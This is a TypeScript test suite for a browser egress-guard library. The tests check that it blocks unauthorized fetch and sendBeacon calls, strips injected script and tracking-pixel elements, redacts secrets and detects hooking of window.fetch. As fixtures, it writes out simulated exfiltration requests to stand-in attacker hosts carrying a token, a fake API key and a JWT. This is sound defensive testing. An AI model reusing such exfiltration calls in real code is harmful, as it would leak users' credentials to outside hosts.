import { afterEach, describe, expect, it, vi } from "vitest";
import { EgressBlockedError, isEgressBlockedError } from "../src/errors.js";
import { createEgressGuard } from "../src/guard.js";
import type { EgressGuard } from "../src/types.js";

describe("runtime interceptors, DOM observer, and tamper tripwire", () => {
  const originalFetch = globalThis.fetch;
  const originalSendBeacon = navigator.sendBeacon;
  let guard: EgressGuard | null = null;

  afterEach(() => {
    guard?.destroy();
    guard = null;
    globalThis.fetch = originalFetch;
    Object.defineProperty(navigator, "sendBeacon", {
      value: originalSendBeacon,
      configurable: true,
      writable: true,
    });
    localStorage.clear();
    document.body.innerHTML = "";
    vi.restoreAllMocks();
  });

  it("blocks unauthorized fetch with EgressBlockedError in enforce mode and allows self/allowlisted origins", async () => {
    const nativeFetchMock = vi.fn(async () => new Response("ok", { status: 200 }));
    globalThis.fetch = nativeFetchMock as typeof globalThis.fetch;

    guard = createEgressGuard({
      mode: "enforce",
      allowOrigins: ["self", "https://api.trusted.test"],
    });
    guard.install();

    await expect(fetch("https://api.trusted.test/health")).resolves.toBeInstanceOf(Response);
    expect(nativeFetchMock).toHaveBeenCalledTimes(1);

    let caught: unknown;
    try {
      await fetch("https://evil-c2.test/exfil?token=secret", {
        method: "POST",
        body: "sk_live_1234567890abcdef1234",
      });
    } catch (err) {
      caught = err;
    }

    expect(isEgressBlockedError(caught)).toBe(true);
    expect((caught as EgressBlockedError).violation.kind).toBe("secret-leak");
    expect((caught as EgressBlockedError).violation.url).toContain("token=%5BREDACTED%5D");
    expect(nativeFetchMock).toHaveBeenCalledTimes(1);
    expect(guard.getSnapshot().blockedCount).toBe(1);
  });

  it("blocks unauthorized sendBeacon in enforce mode and allows in report-only mode", () => {
    const beaconMock = vi.fn(() => true);
    Object.defineProperty(navigator, "sendBeacon", {
      value: beaconMock,
      configurable: true,
      writable: true,
    });

    guard = createEgressGuard({
      mode: "enforce",
      allowOrigins: ["self"],
    });
    guard.install();

    expect(navigator.sendBeacon("https://tracker-evil.test/b", "data")).toBe(false);
    expect(beaconMock).not.toHaveBeenCalled();

    guard.setMode("report-only");
    expect(navigator.sendBeacon("https://tracker-evil.test/b", "data")).toBe(true);
    expect(beaconMock).toHaveBeenCalledTimes(1);
    expect(guard.getSnapshot().reportedCount).toBe(1);
  });

  it("neutralizes injected unauthorized <script> and <img> DOM elements via MutationObserver", async () => {
    guard = createEgressGuard({
      mode: "enforce",
      allowOrigins: ["self"],
    });
    guard.install();

    const script = document.createElement("script");
    script.src = "https://skimmer-cdn.test/evil.js";
    document.body.appendChild(script);

    const img = document.createElement("img");
    img.src = "https://pixel-exfil.test/p.gif?jwt=123";
    document.body.appendChild(img);

    // MutationObserver runs on microtask queue
    await new Promise((r) => setTimeout(r, 10));

    expect(document.body.contains(script)).toBe(false);
    expect(img.getAttribute("src")).toBeNull();
    expect(guard.getSnapshot().blockedCount).toBeGreaterThanOrEqual(2);
  });

  it("detects post-boot window.fetch prototype tampering via checkIntegrity() and restores wrapper", () => {
    const nativeFetchMock = vi.fn(async () => new Response("ok"));
    globalThis.fetch = nativeFetchMock as typeof globalThis.fetch;

    guard = createEgressGuard({
      mode: "enforce",
      allowOrigins: ["self"],
    });
    guard.install();

    const guardedRef = globalThis.fetch;
    // Simulate a compromised dependency hooking window.fetch
    globalThis.fetch = vi.fn() as typeof globalThis.fetch;

    const findings = guard.checkIntegrity();
    expect(findings).toHaveLength(1);
    expect(findings[0]?.kind).toBe("prototype-tamper");
    expect(findings[0]?.url).toBe("window.fetch");
    // Guard restored itself
    expect(globalThis.fetch).toBe(guardedRef);

    // Clean teardown restores pristine native fetch
    guard.destroy();
    expect(globalThis.fetch).toBe(nativeFetchMock);
  });
});
